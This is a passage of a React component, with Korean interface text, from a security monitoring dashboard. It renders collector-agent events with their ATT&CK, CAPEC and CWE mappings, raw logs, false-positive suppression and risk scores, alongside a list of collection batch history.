              </h3>
              <p className="text-[11px] text-slate-500 dark:text-slate-400">
                수집 에이전트와 소스 경로 추적 정보(Provenance)를 포함하여 정규화 및 위험 점수를 산출한 결과입니다.
              </p>
            </div>
            <button
              type="button"
              onClick={onNavigateToNavigator}
              className="inline-flex items-center gap-1 text-xs font-medium text-blue-600 dark:text-blue-400 hover:underline"
            >
              <span>히트맵에서 매핑 분포 보기</span>
              <ArrowRight className="w-3.5 h-3.5" />
            </button>
          </div>

          <div className="overflow-x-auto">
            <table className="w-full text-left border-collapse">
              <thead>
                <tr className="bg-slate-50 dark:bg-slate-800/60 border-b border-slate-200 dark:border-slate-800 text-[11px] font-semibold text-slate-600 dark:text-slate-300">
                  <th className="py-2.5 px-3 whitespace-nowrap">수집 에이전트 · 소스 경로</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">자산 · IP</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">매핑 결과 (ATT&amp;CK → CAPEC → CWE)</th>
                  <th className="py-2.5 px-3 min-w-[200px]">정규화 로그 · 분석</th>
                  <th className="py-2.5 px-3 text-right whitespace-nowrap">위험도</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-200 dark:divide-slate-800 text-xs">
                {agentProvenanceEvents.map((evt) => {
                  const asset = MONITORED_ASSETS.find((a) => a.id === evt.assetId);
                  const tactic = ATTACK_TACTICS.find((t) => t.id === evt.tacticId);
                  return (
                    <tr
                      key={evt.id}
                      className={`align-top ${
                        evt.suppressedAsNoise
                          ? 'bg-slate-50/60 dark:bg-slate-900/40 opacity-75'
                          : 'hover:bg-slate-50 dark:hover:bg-slate-800/30'
                      }`}
                    >
                      <td className="py-3 px-3 space-y-0.5 max-w-[240px]">
                        <div className="font-semibold text-slate-900 dark:text-slate-100 truncate">
                          {evt.collectorAgent || evt.deviceVendor || evt.deviceCategory}
                        </div>
                        <div
                          className="font-mono text-[10px] text-slate-500 dark:text-slate-400 truncate"
                          title={evt.sourcePath || `${evt.deviceCategory} · ${evt.sourceType}`}
                        >
                          {evt.sourcePath || `${evt.deviceCategory} · ${evt.sourceType}`}
                        </div>
                        <div className="font-mono text-[10px] text-slate-400 tabular-nums">
                          {evt.timestamp.slice(5, 19).replace('T', ' ')}
                        </div>
                      </td>

                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-medium text-slate-900 dark:text-slate-100">
                          {asset?.name ?? evt.assetId}
                        </div>
                        <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                          {evt.sourceIp}
                        </div>
                      </td>

                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-mono font-semibold text-blue-700 dark:text-blue-400">
                          {evt.attackId} → {evt.capecId}
                        </div>
                        <div className="text-[11px] text-slate-500 dark:text-slate-400">
                          {tactic?.nameKo ?? evt.tacticId} · {evt.cweId}
                        </div>
                      </td>

                      <td className="py-3 px-3 space-y-1">
                        <div className="font-mono text-[11px] text-slate-700 dark:text-slate-300 bg-slate-100 dark:bg-slate-800/80 px-2 py-1 rounded break-all">
                          {evt.rawLog}
                        </div>
                        <div className="text-[11px] text-slate-600 dark:text-slate-400">
                          {evt.reasoningKo}
                        </div>
                        {evt.suppressedAsNoise && (
                          <div className="inline-flex items-center gap-1 text-[11px] text-emerald-700 dark:text-emerald-400 font-medium">
                            <ShieldCheck className="w-3.5 h-3.5" />
                            <span>오탐 억제: {evt.suppressionReason}</span>
                          </div>
                        )}
                      </td>

                      <td className="py-3 px-3 text-right whitespace-nowrap font-mono tabular-nums">
                        <div
                          className={`text-sm font-semibold ${
                            evt.suppressedAsNoise
                              ? 'text-slate-500 dark:text-slate-400'
                              : evt.assetRiskScore >= 12
                              ? 'text-red-700 dark:text-red-400'
                              : 'text-amber-700 dark:text-amber-400'
                          }`}
                        >
                          {evt.assetRiskScore.toFixed(1)}
                        </div>
                        <div className="text-[10px] text-slate-500 dark:text-slate-400">
                          {evt.suppressedAsNoise ? '억제됨' : `${evt.confidence}% 신뢰`}
                        </div>
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        </div>

        {/* Batch History by Collector Configuration */}
        <div className="xl:col-span-4 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex items-center justify-between">
            <div className="flex items-center gap-1.5 text-sm font-semibold text-slate-900 dark:text-slate-100">
              <Database className="w-4 h-4 text-blue-600" />
              <span>수집 실행 배치 이력 ({batches.length})</span>
            </div>
          </div>

          <div className="divide-y divide-slate-200 dark:divide-slate-800 max-h-[540px] overflow-y-auto">
            {batches.map((b) => (
              <div key={b.id} className="p-3.5 space-y-1 text-xs">
                <div className="flex items-center justify-between gap-2">
                  <span className="font-semibold text-slate-900 dark:text-slate-100 truncate">
                    {b.name}
                  </span>
                  <span className="font-mono text-[11px] text-blue-700 dark:text-blue-400 shrink-0">
                    {b.collectionMode === 'realtime' ? '실시간' : '기간/배치'}
                  </span>
                </div>
                {b.connectorSummary && (
                  <div className="font-mono text-[11px] text-slate-600 dark:text-slate-300">
                    에이전트 커넥터: {b.connectorSummary}
                  </div>
                )}
                <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400 tabular-nums">
                  기간: {b.periodStart.slice(0, 16).replace('T', ' ')} ~ {b.periodEnd.slice(0, 16).replace('T', ' ')}
                </div>
                <div className="text-[11px] text-slate-600 dark:text-slate-400">
                  장비군: {b.deviceCategories.join(' · ')}
                </div>
                <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400 tabular-nums">
                  수집 {b.totalLines}건 · 활성 {b.activeCount}건 · 억제 {b.suppressedCount}건
                </div>
              </div>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
};
